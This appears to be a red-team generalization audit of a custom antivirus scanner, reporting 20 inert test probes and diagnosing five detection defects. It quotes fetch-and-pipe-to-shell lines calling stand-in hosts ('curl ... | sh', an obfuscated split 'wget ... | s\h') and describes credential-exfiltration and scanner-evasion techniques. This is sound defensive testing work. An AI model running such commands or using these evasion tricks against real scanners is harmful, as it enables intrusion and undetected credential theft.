# HearthAV Custom Scanner v5 — Independent Red-Team Law 5 Unseen Generalization Audit (H9)

- **Hypothesis:** `H9` — Law 5 Post-Fix Unseen Generalization Audit
- **Auditor Role:** Independent Red-Team Generalization Auditor (**strictly read-only over `HearthAV/`**)
- **Branch:** `research/scan-v5/redteam-gen` (branched cleanly from `research/scanner-v5` @ `6455b3c`)
- **Scope:** Strictly HearthAV custom static scanner stack (**excluding ClamAV**):
  - Python: `HearthAV/src/scanning/` (`hearthprobe*.py`, `scanner.inspect_static`, `inspection.py`, `hearthprobe_explain.py`), `HearthAV/src/audit_policy/` (`alert_rules.py`, `audit_records.py`, `investigation.py`)
  - Rust: `HearthAV/core/crates/hearth-probe/` (`ProbeEngine::scan_bytes_detailed`, Stages 0–4B, `#![forbid(unsafe_code)]`)
- **Evaluation Environments:**
  - **Python & Desktop Static Pipeline:** Ephemeral air-gapped Hardware KVM VM (`hearthav-kvm-testvm:v1`, `Linux 6.8.0-163-generic`, `Python 3.12.3`, `-nic none`)
  - **Rust `hearth-probe`:** Offline Docker container (`hearthav-lab:phase3`, `--network none`, `-u 1000:1000`, `HearthAV/core:ro`, `$HOME/.cargo:ro`)
- **Audit Runner & Raw Evidence (All New Files; Frozen H7 Reports Untouched):**
  - Runner: [`research/scanner_v5/redteam/redteam_generalization_v5.py`](redteam_generalization_v5.py)
  - Merged Report: [`research/scanner_v5/redteam/results/redteam_gen_v5_report.json`](results/redteam_gen_v5_report.json)
  - Raw Captures: [`redteam_gen_py_vm.json`](results/redteam_gen_py_vm.json), [`redteam_gen_rs_docker.json`](results/redteam_gen_rs_docker.json)

---

## Executive Verdict: **`REJECT`**

Under **Law 5**, achieving `100.0%` on the previously disclosed 90-probe H7 wargame (`S3_C4_BLUE_HARDENED`, verified independently below) proves remediation of seen fixtures, **not** true root-cause generalization.

To test genuine generalization, we authored **20 brand-new, unseen, 100% inert probes (`GEN_01`–`GEN_20`)** with programmatic proof of **`0 / 571` SHA-256 overlap** against both the 481-case internal corpus and all 90 H7 probes, exercising the **exact same 14 H7 root-cause classes (`RC-A1..A7`, `RC-B1..B3`, `RC-C1..C3`, `RC-E1`)** plus Suite D stress using **different syntax, encodings, libraries, languages, container formats, and escape sequences**.

### Honest Summary of Findings
1. **Substantial Genuine Structural Remediation (`10 / 14` RC classes generalized cleanly; `15 / 20` probes passed unified):**
   - **Unseen Threat Recall** jumped from `18.75%` (H7 pre-fix) to **`90.0%` (`9/10`) unified** — and **`100.0%` (`10/10`) in Rust `hearth-probe`!**
   - **`RC-A1`, `RC-A3`, `RC-A4`, `RC-A5`, `RC-A6`, `RC-A7`, `RC-B1`, `RC-C1`, `RC-C2`, `RC-C3`, and `Suite D`** all generalized across unseen variants: fake nested DER `SEQUENCE { SEQUENCE ... }` PEM XOR smuggling (`GEN_03`), Perl `LWP::UserAgent` POST (`GEN_04`), hex IMDS `0xa9fea9fe` + `gethostbyname_ex` (`GEN_05`), multi-line `~/.zshrc` via `open(rc_path, 'a')` (`GEN_06`), npm `"prepack"` (`GEN_07`), `os.scandir` + `AESGCM` + `shutil.move` (`GEN_08`), RV64GC `c.nop` + `c.li` interleaved before `{memfd_create(279), execve(221)}` (`GEN_09`), Node `vm.runInNewContext` (`GEN_10`), `async def eval` + `cursor.exec()` + `'''...'''` docstring (`GEN_11`), Rust `/* ... */` multi-line block comments in `build.rs` (`GEN_12`), SOC ```` ```sh ```` Markdown fences (`GEN_16`), full C1 OSC / PM / Soft Hyphen / Unicode Tag / XML hex entity / bracket-injection / idempotence / `audit_records(details=True)` Pango escaping (`GEN_17`), valid 4.54 MiB `.tar.gz` -> `coverage.probe_size` (`GEN_18`), and 574 KiB pathological stress (`GEN_20`, `0` crashes/panics/hangs).
2. **Why the Formal Verdict MUST Be `REJECT` (5 Concrete Overfitting / Residual Defects Failed 2 Mandatory Law 5 Gates):**
   - **Unseen Benign-Twin FPR = `50.0%` unified (`3/6`)** — **`33.33%` (`2/6`) in BOTH Python `hearthprobe` AND Rust `hearth-probe`**, and **`50.0%` (`3/6`) in `scanner.inspect_static`** — failing the mandatory **`= 0.0%`** Benign-Twin FPR gate!
     - **`GEN_14` (`RC-B3`):** `Path.home().joinpath('.aws', 'credentials').exists()` + telemetry POST triggered a **`T4` CRITICAL false positive (`score=9.0`, `ACG_CRED_EXFIL`) in Python `hearthprobe`, `scanner.inspect_static`, AND Rust `hearth-probe`** because both H8a and H8b guarded direct credential literals (`.netrc`, `.aws/credentials`) while leaving the adjacent dynamic path-assembly branch (`dyn_path:.aws+credentials`) completely unguarded.
     - **`GEN_13` (`RC-B2`):** A benign `pytest` WAF unit-test module combining `"curl https://blocked.example/x | sh"`, `zlib.decompress`, and a fixed-argv `subprocess.run(['python3', '-m', 'pytest', '-q'])` triggered **`T3` false positives (`ACG_STAGED_REMOTE_EXEC`, `ACG_OBFUSCATED_EXEC`, `script.download_shell`) in ALL THREE engines** because H8a/H8b's test-fixture suppression disables itself whenever `subprocess` appears anywhere in the file.
     - **`GEN_15` (`RC-B3`):** A benign encrypted copy-only backup using `os.scandir` + `Path(entry.path).read_bytes()` + `(vault / ...).write_bytes(box.encrypt(data))` passed PyHP (`T0`) and Rust (`T0`) cleanly, **but triggered `script.recursive_rewrite` FP in `scanner.inspect_static`** due to a fallback bug in `inspection.has_inplace_crypto_rewrite()` when `Path(...)` expressions are not simple variable names.
   - **Unseen Evasion & Parity Divergence (`GEN_02`, `RC-A2` + `RC-E1`):** Reversed `base64(bz2(...))` wrapping valid POSIX double-quote & backslash-split `w"g"e"t" -qO- https://gen02-stage.example/p.sh | s\h` was caught at **`T4` (`9.9`) by Rust `hearth-probe`**, **but completely EVADED Python `hearthprobe` (`T0`, `score=0.5`) and `scanner.inspect_static`** because Python Stage 1 runs `_fold_posix_shell_words()` **only on depth-0 `seed_slices`**, never on decoded child layers popped from `worklist`.
   - **Unseen Multi-Family Corroboration Tier Cliff (`GEN_19`, `RC-E1`):** On a compressed `.tar.gz` containing `.kube/config` + `.gnupg/private-keys-v1.d/key.key` + `setup.sh`, **BOTH Python AND Rust emitted BOTH `archive.private_stores_v2` (`sev=7.5`, stage0) and `ACG_STAGED_REMOTE_EXEC` (`sev=7.5`, stage2)** without short-circuit (100% signal parity!), **but fused to `score=8.4` (`T3`), `0.1` points below the `T4` (`>= 8.5`) threshold** (`7.5 + 0.5 + 0.4 = 8.4`), failing the `GEN_19` `T4` expectation.

All 5 residual defects are tightly localized and directly actionable for a surgical Blue-Team `H10` pass, but shipping with a `50.0%` unified (`33.33%` core engine) unseen benign-twin FPR (including a `T4` FP on idiomatic `pathlib` `.exists()`) and a Python-only Stage 1 depth-0 evasion cannot pass Law 5 sign-off.

---

## Law 5 Gate Evaluation Scorecard

| Law 5 Generalization Gate | Threshold | Measured Value | Status |
| :--- | :---: | :---: | :---: |
| **Unseen Generalization Threat Recall (`GEN_01`–`GEN_10`)** | `>= 90.0%` *(target `100%`)* | **`90.0%`** (`9/10` unified; PyHP `90.0%`, Static `90.0%`, **Rust `100.0%` `10/10`**) | **PASS** *(floor met; `GEN_02` Py miss)* |
| **Unseen Generalization Benign-Twin FPR (`GEN_11`–`GEN_16`)** | `= 0.0%` (`0` FPs) | **`50.0%`** (`3/6` unified; PyHP `33.33%` `2/6`, Static `50.0%` `3/6`, Rust `33.33%` `2/6`) | **FAIL** |
| **Unseen Context / Sanitization / Provenance / Coverage (`GEN_17`–`GEN_19`)** | `= 100.0%` | **`66.67%`** (`2/3` unified: `GEN_17` PASS, `GEN_18` PASS, `GEN_19` `T3`/`8.4` < `T4`/`8.5`) | **FAIL** |
| **Unseen Adversarial Stress & ReDoS (`GEN_20`)** | `= 100.0%` (`0` crashes/panics/hangs `> 250 ms`) | **`100.0%`** (`1/1`; `0` crashes, `0` Rust panics; PyHP `49.30 ms`, Static `109.45 ms`, Rust `5.76 ms`) | **PASS** |
| **Python ↔ Rust Cross-Engine Parity (all 20 unseen probes)** | `>= 95.0%` & `0` Rust panics | **`95.0%`** (`19/20`, `0` panics, `1` hard diff: `GEN_02` Py `T0` vs Rust `T4`) | **PASS** *(borderline)* |
| **H7 90-Probe Post-Blue Verification (`S3_C4_BLUE_HARDENED`)** | `= 100.0%` across all 5 suites | **`100.0%`** (`A=32/32`, `B=0/24 FP`, `C=19/19`, `D=15/15`, `E=90/90`) | **PASS** |
| **Formal H9 Law 5 Disposition** | All Gates PASS | **2 Mandatory Gates Failed** (`FPR = 50.0%`, `Context = 66.67%`) | **`REJECT`** |

---

## Programmatic SHA-256 Disjointness & Safety Proof (`0 / 571` Overlap)

Verified programmatically inside `redteam_generalization_v5.py:verify_disjointness_and_hygiene()` across both the KVM VM and Offline Docker runs, and persisted in [`results/redteam_gen_v5_report.json`](results/redteam_gen_v5_report.json):

| Verification Invariant | Proof Result |
| :--- | :--- |
| Internal Corpus Checked | `research/scanner_v5/corpus/scanner_v5_corpus.json` (`481` unique SHA-256 digests) |
| Internal Corpus `corpus_sha256` | `350c852ed9e4645cf99858ff1cf6afe81f2c04bc1a05003f7730ff128f9295c4` |
| Prior H7 Red-Team Probes Checked | `research/scanner_v5/redteam/redteam_wargame_v5.py` (`90` unique SHA-256 digests) |
| **Total Prior Probe Digests Checked** | **`571`** (`481` corpus + `90` H7 Red-Team) |
| Brand-New H9 Unseen Generalization Probes | **`20`** (`10` Suite A + `6` Suite B + `3` Suite C + `1` Suite D; all `20` in Suite E) |
| **SHA-256 Overlap vs. 481 Corpus Cases** | **`0 / 481`** |
| **SHA-256 Overlap vs. 90 H7 Red-Team Probes** | **`0 / 90`** |
| **Total SHA-256 Overlap vs. All 571 Prior Probes** | **`0 / 571` (ZERO overlap — 100% unseen)** |
| Internal Duplicate SHA-256s in H9 Suite | **`0`** (`20 / 20` globally unique digests) |
| RFC 2606 / RFC 5737 Inertness Hygiene Violations | **`0`** (all URLs `*.example` / `*.invalid` / link-local IMDS; all IPs RFC 5737 `198.51.100.x`) |
| ClamAV Exclusion | **100% Excluded** (`libclamav`, `hearth-engine`, `FreshClam`, `DailyEngine` never imported or invoked) |
| `HearthAV/` Read-Only Integrity (`git diff 6455b3c..HEAD -- HearthAV/`) | **100% EMPTY** (`0` files modified, created, or deleted under `HearthAV/`) |

---

## Complete 20-Probe Unseen Generalization Results (`GEN_01`–`GEN_20`)

| Probe | Suite | RC Class | Size | SHA-256 (12) | PyHP (`tier` / `score` / `ms`) | Static (`det` / rules / `ms`) | Rust (`tier` / `score` / `ms`) | Parity | Unified |
| :--- | :---: | :---: | ---: | :---: | :--- | :--- | :--- | :---: | :---: |
| **`GEN_01`** | A | `RC-A1` | 498 B | `916b3d921979` | `T4` / `10.0` / `1.29 ms` (`ACG_NETWORK_SHELL`, `ACG_OBFUSCATED_EXEC`) | `True` (`probe.reverse_shell`, `script.decode_execute`, +2) / `1.33 ms` | `T4` / `9.3` / `0.27 ms` (`ACG_NETWORK_SHELL`, `ACG_OBFUSCATED_EXEC`) | YES | **PASS** |
| **`GEN_02`** | A | `RC-A2` | 266 B | `a4e207915e0b` | **`T0` / `0.5`** / `3.28 ms` *(EVADED)* | **`False`** (`[]`) / `2.83 ms` *(EVADED)* | **`T4` / `9.9`** / `1.68 ms` (`ACG_OBFUSCATED_EXEC`, `ACG_STAGED_REMOTE_EXEC`, +4) | **NO** | **FAIL** |
| **`GEN_03`** | A | `RC-A3` | 449 B | `0bbc0235e9b7` | `T4` / `9.9` / `2.21 ms` (`ACG_OBFUSCATED_EXEC`, `ACG_STAGED_REMOTE_EXEC`, `obf.xor_single_byte_recovered`) | `True` (`probe.decode_exec`, `probe.fetch_exec`, `probe.obfuscation`) / `1.59 ms` | `T4` / `9.9` / `0.38 ms` (`ACG_OBFUSCATED_EXEC`, `ACG_STAGED_REMOTE_EXEC`, `obf.xor_single_byte_recovered`) | YES | **PASS** |
| **`GEN_04`** | A | `RC-A4` | 309 B | `3d81c12d6aa2` | `T4` / `8.5` / `0.34 ms` (`ACG_CRED_EXFIL`) | `True` (`probe.credential_exfil`) / `0.60 ms` | `T4` / `8.5` / `0.07 ms` (`ACG_CRED_EXFIL`) | YES | **PASS** |
| **`GEN_05`** | A | `RC-A5` | 320 B | `34fc7c3d63c7` | `T4` / `9.0` / `0.63 ms` (`ACG_COVERT_DNS_EXFIL`) | `True` (`file.cloud_imds`, `probe.dns_exfil`) / `0.77 ms` | `T4` / `9.0` / `0.11 ms` (`ACG_COVERT_DNS_EXFIL`) | YES | **PASS** |
| **`GEN_06`** | A | `RC-A6` | 287 B | `4db7e238f52d` | `T3` / `7.5` / `0.28 ms` (`ACG_PERSIST_CLASSIC`) | `True` (`probe.persistence`) / `0.44 ms` | `T3` / `7.5` / `0.14 ms` (`ACG_PERSIST_CLASSIC`) | YES | **PASS** |
| **`GEN_07`** | A | `RC-A6` | 195 B | `218015f66d67` | `T3` / `8.0` / `0.20 ms` (`ACG_SUPPLY_CHAIN_HOOK`) | `True` (`developer.install_hook`, `probe.supply_chain`) / `0.60 ms` | `T3` / `8.0` / `0.09 ms` (`ACG_SUPPLY_CHAIN_HOOK`) | YES | **PASS** |
| **`GEN_08`** | A | `RC-A7` | 581 B | `f326d699960b` | `T4` / `8.5` / `0.49 ms` (`ACG_STEALTH_RANSOMWARE`) | `True` (`script.recursive_rewrite`, `probe.ransomware`) / `0.63 ms` | `T4` / `8.5` / `0.27 ms` (`ACG_STEALTH_RANSOMWARE`) | YES | **PASS** |
| **`GEN_09`** | A | `RC-A7` | 340 B | `cd899c55f601` | `T4` / `9.0` / `0.18 ms` (`elf.raw_syscall_fileless`) | `True` (`probe.binary`) / `0.21 ms` | `T4` / `9.0` / `0.02 ms` (`elf.raw_syscall_fileless`) | YES | **PASS** |
| **`GEN_10`** | A | `RC-E1` | 344 B | `4ee30574b19b` | `T3` / `7.0` / `0.40 ms` (`ACG_OBFUSCATED_EXEC`) | `True` (`probe.decode_exec`) / `0.52 ms` | `T3` / `7.0` / `0.29 ms` (`ACG_OBFUSCATED_EXEC`) | YES | **PASS** |
| **`GEN_11`** | B | `RC-B1` | 331 B | `06f53078e5d3` | `T0` / `0.0` / `0.29 ms` (Clean) | `False` (`[]`) / `0.42 ms` (Clean) | `T0` / `0.0` / `0.08 ms` (Clean) | YES | **PASS** |
| **`GEN_12`** | B | `RC-B2` | 291 B | `d7c82a991818` | `T0` / `0.0` / `0.19 ms` (Clean) | `False` (`[]`) / `0.23 ms` (Clean) | `T0` / `0.0` / `0.02 ms` (Clean) | YES | **PASS** |
| **`GEN_13`** | B | `RC-B2` | 422 B | `665b434c8ed5` | **`T3` / `8.0`** / `0.48 ms` **FP** (`ACG_STAGED_REMOTE_EXEC`, `ACG_OBFUSCATED_EXEC`) | **`True` FP** (`script.download_shell`, `probe.fetch_exec`, `probe.decode_exec`) / `0.68 ms` | **`T3` / `8.0`** / `0.46 ms` **FP** (`ACG_STAGED_REMOTE_EXEC`, `ACG_OBFUSCATED_EXEC`) | YES | **FAIL** |
| **`GEN_14`** | B | `RC-B3` | 310 B | `8d1a5226b294` | **`T4` / `9.0`** / `0.29 ms` **FP** (`ACG_CRED_EXFIL`) | **`True` FP** (`probe.credential_exfil`) / `0.47 ms` | **`T4` / `9.0`** / `0.05 ms` **FP** (`ACG_CRED_EXFIL`) | YES | **FAIL** |
| **`GEN_15`** | B | `RC-B3` | 460 B | `c60887a5808c` | `T0` / `0.0` / `0.39 ms` (Clean) | **`True` FP** (`script.recursive_rewrite`) / `0.67 ms` | `T0` / `0.0` / `0.09 ms` (Clean) | YES | **FAIL** |
| **`GEN_16`** | B | `RC-B3` | 452 B | `d6a0c9402242` | `T0` / `0.0` / `0.42 ms` (Clean) | `False` (`[]`) / `0.45 ms` (Clean) | `T0` / `0.0` / `0.25 ms` (Clean) | YES | **PASS** |
| **`GEN_17`** | C | `RC-C1+C2` | 361 B | `46ae44587c02` | `T3` / `7.5` / `0.39 ms` (`0` leaks, idempotent, full `stage_drop.sh` prov) | `True` (`probe.fetch_exec`; Pango escaped in `details=True`) / `0.49 ms` | `T3` / `7.5` / `0.13 ms` (`ACG_STAGED_REMOTE_EXEC`) | YES | **PASS** |
| **`GEN_18`** | C | `RC-C3` | 4,764,301 B | `50eee8e2fde5` | `T0` / `0.0` / `20.64 ms` (`incomplete=True`, 4 limits) | `False` (`limit=['coverage.probe_size']`) / `4.26 ms` | `T0` / `0.0` / `32.84 ms` (`incomplete=True`, 4 gaps) | YES | **PASS** |
| **`GEN_19`** | C | `RC-E1` | 414 B | `45c9b12862b3` | **`T3` / `8.4`** / `0.73 ms` (`archive.private_stores_v2`, `ACG_STAGED_REMOTE_EXEC`) | `True` (`probe.archive_names`, `probe.fetch_exec`) / `0.66 ms` | **`T3` / `8.4`** / `0.14 ms` (`archive.private_stores_v2`, `ACG_STAGED_REMOTE_EXEC`) | YES | **FAIL** *(8.4 < T4 8.5)* |
| **`GEN_20`** | D | `Suite-D` | 574,627 B | `6e86608f56bb` | `T4` / `8.9` / `49.30 ms` (`0` crash, `< 250 ms`) | `True` / `109.45 ms` (`0` crash, `< 250 ms`) | `T4` / `9.9` / `5.76 ms` (`0` panic, `< 250 ms`) | YES | **PASS** |

---

## Generalization Matrix Across All 14 H7 Root-Cause Classes

| Root-Cause Class | H9 Unseen Probe(s) | Generalization Verdict | Assessment |
| :--- | :---: | :---: | :--- |
| **`RC-A1`** (`builtins` / `importlib` reflection) | `GEN_01` | **GENERALIZED** | `importlib.import_module('built'+'ins')` + `lzma` + `getattr(..., 'ex'+'ec')` caught at `T4` across PyHP, Static, and Rust. |
| **`RC-A2`** (Reversed encoded blobs + POSIX word unquoting) | `GEN_02` | **PARTIAL (Python Miss)** | **Rust generalized (`T4`, `9.9`)**; **Python evaded (`T0`, `0.5`)** because `_fold_posix_shell_words` runs only at depth 0, not on decoded child layers. |
| **`RC-A3`** (H3 PEM ASN.1 prefix spoof) | `GEN_03` | **GENERALIZED** | Fake nested `SEQUENCE { SEQUENCE { xor(0x3C) } }` PEM (no X.509 OID / `BIT STRING`, zero `eval`/`exec` crutch) properly retained & XOR-cracked (`T4` in PyHP, Static, Rust). |
| **`RC-A4`** (Multi-language HTTP POST & modern `pwsh`) | `GEN_04` | **GENERALIZED** | Perl `LWP::UserAgent->new->post(...)` stealing `~/.ssh/id_ed25519` caught at `T4` (`ACG_CRED_EXFIL`) across all 3 engines. |
| **`RC-A5`** (IMDS obfuscation, DNS `gethostbyname*`, cred stores) | `GEN_05` | **GENERALIZED** | Hex IMDS (`0xa9fea9fe`) + `socket.gethostbyname_ex` DNS exfil caught at `T4` (`ACG_COVERT_DNS_EXFIL`, `file.cloud_imds`) across all 3 engines. |
| **`RC-A6`** (Multi-line persistence, supply-chain, AI-agent) | `GEN_06`, `GEN_07` | **GENERALIZED** | Multi-line `~/.zshrc` append via `open(rc_path, 'a')` (`T3`) and `package.json` `"prepack"` (`T3`) both caught cleanly across all 3 engines. |
| **`RC-A7`** (`os.scandir`/`shutil.move`, ELF `{memfd_create, execve}`, RV64GC RVC) | `GEN_08`, `GEN_09` | **GENERALIZED** | `os.scandir` + `AESGCM` + `shutil.move` (`T4`) AND RV64GC `c.nop` + `c.li t0, 1` + `{memfd_create(279), execve(221)}` (`T4`) both caught cleanly across all 3 engines. |
| **`RC-B1`** (Method defs/calls & docstrings `DECODE+EXEC` FPs) | `GEN_11` | **GENERALIZED** | `async def eval`, `cursor.exec()`, `'''...'''` docstring + `b64decode` cleanly `T0` (`0` FPs) across PyHP, Static, and Rust. |
| **`RC-B2`** (`build.rs` comments, `subprocess`, WAF unit-test FPs) | `GEN_12`, `GEN_13` | **PARTIAL (Overfit on `GEN_13`)** | Rust `/* ... */` multi-line block comments in `build.rs` generalized (`GEN_12` Clean `T0`), **but `GEN_13` (`pytest` WAF fixture + benign `subprocess.run(['python3', '-m', 'pytest', '-q'])`) FP'd at `T3` in ALL THREE engines**. |
| **`RC-B3`** (Existence checks, copy-only encrypted backups, defensive Markdown) | `GEN_14`, `GEN_15`, `GEN_16` | **PARTIAL (Overfit on `GEN_14` & `GEN_15`)** | SOC ```` ```sh ```` Markdown guide generalized (`GEN_16` Clean `T0`); **but `GEN_14` (`Path.joinpath('.aws', 'credentials').exists()`) FP'd at `T4` in ALL THREE engines, and `GEN_15` (`os.scandir` + `Path(...).read_bytes()` + `(vault / ...).write_bytes`) FP'd in `scanner.inspect_static` (`script.recursive_rewrite`)**. |
| **`RC-C1`** (Display sanitization: C1 OSC, PM, Tags, XML hex entities, Pango in `details=True`, idempotence) | `GEN_17` | **GENERALIZED** | `0` raw leaks, `0` C1/PM bodies, `0` Tags/Soft-Hyphen, `&amp;#x3c;b&amp;#x3e;SAFE&amp;RAW`, Pango escaped in `audit_records.record(details=True)`, strict `sanitize_display_text` idempotence verified! |
| **`RC-C2`** (Provenance bracket-injection truncation) | `GEN_17` | **GENERALIZED** | Member `sub]spoof[dir]stage_drop.sh` percent-escaped to `sub%5Dspoof%5Bdir%5Dstage_drop.sh`; provenance preserved intact with `stage_drop.sh`. |
| **`RC-C3`** (Coverage specificity on >4 MiB archive) | `GEN_18` | **GENERALIZED** | Valid ~4.54 MiB `.tar.gz` emitted `incomplete=True` in Py & Rust and mapped specifically to `coverage.probe_size` (never opaque `coverage.probe`). |
| **`RC-E1`** (Py↔Rust parity: Node `vm`, archive corroboration, all 20 probes) | `GEN_10`, `GEN_19`, Suite E | **PARTIAL (`GEN_02` drift + `GEN_19` `8.4 < 8.5`)** | Node `vm.runInNewContext` generalized at `T3` in Py & Rust (`GEN_10`); `.tar.gz` corroboration emitted BOTH `archive.private_stores_v2` and `ACG_STAGED_REMOTE_EXEC` in Py & Rust (`GEN_19`), **but scored `8.4` (`T3`) instead of `T4` (`8.5`)**, and `GEN_02` introduced 1 new Py↔Rust parity divergence (`95.0%`). |
| **`Suite D`** (Parser stress, ReDoS & malformed binary bounds) | `GEN_20` | **GENERALIZED** | 574 KiB pathological mix scanned with `0` crashes, `0` Rust panics, PyHP `49.30 ms`, Static `109.45 ms`, Rust `5.76 ms` (all `< 250 ms`). |

---

## White-Box Forensic Root-Cause Analysis of the 5 Law 5 Failures

### Defect 1 (`GEN_02` — `RC-A2` + `RC-E1`): Python Stage 1 Runs POSIX Word Unquoting ONLY at Depth 0
- **Observed Behavior:**
  - Rust `hearth-probe`: **`T4` (`score=9.9`)** — `['ACG_OBFUSCATED_EXEC', 'ACG_STAGED_REMOTE_EXEC', 'obf.compressed_encoded_payload', 'obf.reversed_string', 'obf.escaped_payload', 'obf.shell_var_concat']`
  - Python `hearthprobe`: **`T0` (`score=0.5`)** — `signals=[]` *(only two Stage 1 modifiers fired, scoring `2 * 0.25 = 0.5 < 1.0`)*
  - `scanner.inspect_static`: **`False` (Clean)**
- **Exact Root Cause:**
  - In `HearthAV/src/scanning/hearthprobe_deobfuscate.py:1130-1152`, Step 3 invokes `_fold_posix_shell_words()` exclusively over `seed_slices` (depth 0).
  - In Step 4 (`hearthprobe_deobfuscate.py:1165-1209`, `while worklist:`), Python successfully reverses `REV_STAGE` (`reversed:L1`), decodes `base64` + decompresses `bz2` (`b64_bz2:L2`), and enqueues the recovered `w"g"e"t" -qO- https://gen02-stage.example/p.sh | s\h` into `worklist` — **but NEVER runs `_normalize_and_fold()` or `_fold_posix_shell_words()` on decoded child layers (`depth >= 1`)!**
  - Stage 2 therefore only inspects raw `w"g"e"t" ... | s\h` and misses `wget` + `| sh`.
  - Rust `stage1/mod.rs` normalizes decoded child layers and catches `GEN_02` cleanly at `T4`.
- **Actionable Fix (Python):** Run bounded `_fold_posix_shell_words()` (and light normalization) on decoded text layers popped from `worklist` in `hearthprobe_deobfuscate.py:1165-1209` (matching Rust `stage1/mod.rs`), capped by the existing `MAX_TOTAL_DECODED_BYTES` budget.

### Defect 2 (`GEN_13` — `RC-B2`): File-Wide `subprocess` Check Defeats Quoted Test-Fixture Suppression in ALL 3 Engines
- **Observed Behavior:**
  - Python `hearthprobe`: **`T3` FP (`score=8.0`)** — `['ACG_STAGED_REMOTE_EXEC', 'ACG_OBFUSCATED_EXEC']`
  - `scanner.inspect_static`: **FP** — `['script.download_shell', 'probe.fetch_exec', 'probe.decode_exec']`
  - Rust `hearth-probe`: **`T3` FP (`score=8.0`)** — `['ACG_STAGED_REMOTE_EXEC', 'ACG_OBFUSCATED_EXEC']`
- **Exact Root Cause:**
  - `GEN_13` (`test_waf_filters.py`) is a realistic `pytest` module with a quoted test literal `sample = "curl https://blocked.example/x | sh"`, a benign `zlib.decompress` roundtrip test, and a benign fixed-argv helper `subprocess.run(['python3', '-m', 'pytest', '-q'], check=False)`.
  - **Python Stage 2 (`HearthAV/src/scanning/hearthprobe_acg.py:508`)** & **`scanner.py:956-960, 1229`:** Suppress `pipe_sh` inside non-shell programming languages (`.py`/`.js`/etc.) ONLY when `not _HOST_EXEC_OR_WRITE_RE.search(txt)` / `not _HOST_EXEC_SINK_B.search(content)`. Because both regexes match literal `subprocess.` **anywhere in the file** — without distinguishing benign fixed-argv `subprocess.run(['python3', '-m', 'pytest', '-q'])` from dynamic/shell execution — the benign helper completely disables quoted-string suppression! Once `pipe_sh` fires on the quoted test string, it sets `strong_exec = True`, which then ALSO pairs with benign `zlib.decompress` across the whole file to fire `ACG_OBFUSCATED_EXEC`.
  - **Rust Stage 2 (`HearthAV/core/crates/hearth-probe/src/stage2/mod.rs:783-790`):** `is_inert_unit_test_fixture()` checks `ACTIVE_APIS` containing bare `"subprocess"`, similarly rejecting any `pytest` / `unittest` file that contains a benign fixed-argv `subprocess.run([...])`, and `extract.rs:554` emits `pipe_sh` unconditionally on quoted Python string literals.
- **Actionable Fix (Python, `scanner.py`, & Rust):** In non-shell source files (`.py`/`.js`/`.ts`/`.rs`/`.go`), only treat `pipe_sh` as `DYNAMIC_EXEC` when paired with an *actual shell/dynamic execution sink* (`shell=True`, `os.system`, `os.popen`, `sh -c`, `child_process.exec`, or writing a `.sh` script) — NOT a benign constant-argv `subprocess.run(['python3', '-m', 'pytest', ...])` that `_has_dynamic_subprocess` already proved safe!

### Defect 3 (`GEN_14` — `RC-B3`): Dynamic Path-Fragment Assembly (`dyn_path:.aws+credentials`) Bypasses Existence-Check Guard in Py & Rust
- **Observed Behavior:**
  - Python `hearthprobe`: **`T4` CRITICAL FP (`score=9.0`)** — `['ACG_CRED_EXFIL']`
  - `scanner.inspect_static`: **FP** — `['probe.credential_exfil']`
  - Rust `hearth-probe`: **`T4` CRITICAL FP (`score=9.0`)** — `['ACG_CRED_EXFIL']`
- **Exact Root Cause:**
  - `HearthAV/src/scanning/hearthprobe_acg.py:437-465` (Python) and `HearthAV/core/crates/hearth-probe/src/stage2/extract.rs:87-252` (Rust) apply `_has_non_existence_cred_match()` / `has_non_existence_cred_ref()` **only** to direct credential literals (e.g., `'.netrc'`, `'.aws/credentials'`).
  - Immediately below (Python lines `446-464`, Rust lines `231-252`), the dynamic path-fragment assembly block (`_PATH_JOIN_OP_RE` + `.aws` + `credentials`) matches `Path.home().joinpath('.aws', 'credentials')` and unconditionally emits `CRED_SOURCE = dyn_path:.aws+credentials` + `dyn_cred_assembly = True` **without checking whether the line is a pure `.exists()` / `.is_file()` / `os.path.exists()` boolean predicate!**
  - Paired with a benign healthcheck `requests.post(...)`, both engines escalate straight to **`T4` (`9.0`) `ACG_CRED_EXFIL`**.
- **Actionable Fix (Python & Rust):** Gate every dynamic path-fragment assembly match (`.ssh`, `.aws`, `.kube`, `.docker`, `.gnupg`) with the same line-level existence-only check (`_has_non_existence_cred_match` / `has_non_existence_cred_ref`) so `Path.home().joinpath(...).exists()` without read/open/transfer verbs is excluded just like `os.path.exists('~/.aws/credentials')`.

### Defect 4 (`GEN_15` — `RC-B3`): `inspection.has_inplace_crypto_rewrite()` Fallback Fires on Copy-Only `Path(...)` Backups in `scanner.inspect_static`
- **Observed Behavior:**
  - Python `hearthprobe`: **`T0` Clean** (`0` FPs)
  - Rust `hearth-probe`: **`T0` Clean** (`0` FPs)
  - `scanner.inspect_static`: **FP (`review`)** — `['script.recursive_rewrite']`
- **Exact Root Cause:**
  - In `HearthAV/src/scanning/inspection.py:629-636, 751-765`:
    - `_READ_VAR_B` only captures `<ident>.read_bytes()` or `open(<ident>, 'rb')`, missing `Path(entry.path).read_bytes()`. Thus `read_vars` is empty (`set()`).
    - `_WRITE_VAR_B` only captures `<ident>.write_bytes()` or `open(<ident>, 'wb')`, missing `(vault / f'{entry.name}.bak').write_bytes(...)`. Thus `_WRITE_VAR_B.search(content)` is `None`.
    - Line 760 then executes:
      ```python
      if not read_vars:
          return b".write_bytes(" in content and not _WRITE_VAR_B.search(content)
      ```
      which returns **`True`** whenever `.write_bytes(` is invoked on a parenthesized `Path` expression like `(vault / f'{entry.name}.bak').write_bytes(...)` — flagging copy-only encrypted backups to a separate destination directory!
- **Actionable Fix (`inspection.py`):** Remove the inverted fallback on line 760 (only return `True` on positive evidence of in-place rewrite, truncation, rename/move, or writing back to the same path expression read from — e.g., capturing `Path(<expr>).read_bytes()` and `Path(<expr>).write_bytes()` and requiring identical target expression or destructive `r+`/`truncate`/`rename`/`replace`/`shutil.move`).

### Defect 5 (`GEN_19` — `RC-E1`): Corroborated `archive.private_stores_v2` + Active `T3` Dropper Scores `8.4` (`T3`), `0.1` Shy of `T4` (`8.5`)
- **Observed Behavior:**
  - Python `hearthprobe`: **`T3` (`score=8.4`)** — `['archive.private_stores_v2', 'ACG_STAGED_REMOTE_EXEC']`
  - Rust `hearth-probe`: **`T3` (`score=8.4`)** — `['archive.private_stores_v2', 'ACG_STAGED_REMOTE_EXEC']`
  - `scanner.inspect_static`: `True` — `['probe.archive_names', 'probe.fetch_exec']` (no short-circuit; both threats disclosed!)
